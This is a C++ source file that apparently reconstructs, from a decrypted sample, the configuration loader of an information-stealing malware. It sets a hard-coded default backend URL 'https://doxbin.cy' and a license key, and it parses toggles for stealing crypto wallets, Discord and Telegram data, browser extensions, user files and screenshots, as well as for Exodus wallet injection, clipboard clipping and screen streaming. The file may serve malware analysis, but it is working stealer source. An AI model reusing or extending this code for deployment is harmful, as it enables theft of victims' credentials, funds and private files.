#include "config.h"
#include "common.h"
#include "portable.h"

#include <algorithm>

namespace mal {

// Literals recovered by statically decrypting the sample's rolling-XOR blobs.
static const char* kBackendUrlError = "Backend URL not configured";
static const char* kLicenseError = "License Key not configured";

Config load_config(const std::string& blob) {
    Config c;

    // The original reads a 64-byte key from .data:0x140333007. Byte 0 is ':'
    // and the key itself is followed by 'X' padding; only the first 19 bytes
    // are meaningful.
    c.license_key = "05B6-C3FC-D25D-AA87";
    c.backend_url = "https://doxbin.cy";

    if (!blob.empty()) {
        const json j = json_parse(blob);
        if (j.contains("backend_url")) c.backend_url = j["backend_url"].get<std::string>();
        if (j.contains("license_key")) c.license_key = j["license_key"].get<std::string>();
        if (j.contains("event_name")) c.event_name = j["event_name"].get<std::string>();
        if (j.contains("mutex_name")) c.mutex_name = j["mutex_name"].get<std::string>();
        if (j.contains("injection_code")) c.injection_code = j["injection_code"].get<std::string>();

        const json& f = j["features"];
        c.enable_screenshot = f.contains("screenshot") && f["screenshot"].get<bool>();
        c.enable_system_info = f.contains("system_info") && f["system_info"].get<bool>();
        c.enable_browser_extensions = f.contains("browser_extensions") && f["browser_extensions"].get<bool>();
        c.enable_crypto_wallets = f.contains("crypto_wallets") && f["crypto_wallets"].get<bool>();
        c.enable_keyword_files = f.contains("keyword_files") && f["keyword_files"].get<bool>();
        c.enable_telegram = f.contains("telegram") && f["telegram"].get<bool>();
        c.enable_desktop_apps = f.contains("desktop_apps") && f["desktop_apps"].get<bool>();
        c.enable_user_folders = f.contains("user_folders") && f["user_folders"].get<bool>();
        c.enable_discord = f.contains("discord") && f["discord"].get<bool>();
        c.enable_exodus_injection = f.contains("exodus_injection") && f["exodus_injection"].get<bool>();
        c.enable_clipper = f.contains("clipper") && f["clipper"].get<bool>();
        c.enable_screen_stream = f.contains("screen_stream") && f["screen_stream"].get<bool>();
        if (j.contains("lab_mode")) c.lab_mode = j["lab_mode"].get<bool>();
    }

    // The original prefixes https:// when the configured URL has no scheme.
    if (c.backend_url.find("://") == std::string::npos)
        c.backend_url.insert(0, "https://");

    if (c.backend_url.empty()) {
        log_line(LogLevel::Error, kBackendUrlError);
        c.backend_url = "https://doxbin.cy";
    }
    if (c.license_key.empty()) {
        log_line(LogLevel::Error, kLicenseError);
        c.license_key = "05B6-C3FC-D25D-AA87";
    }
    if (c.event_name.empty()) c.event_name = "NEW EXECUTION";
    if (c.mutex_name.empty()) c.mutex_name = "binder-child";
    return c;
}

} // namespace mal
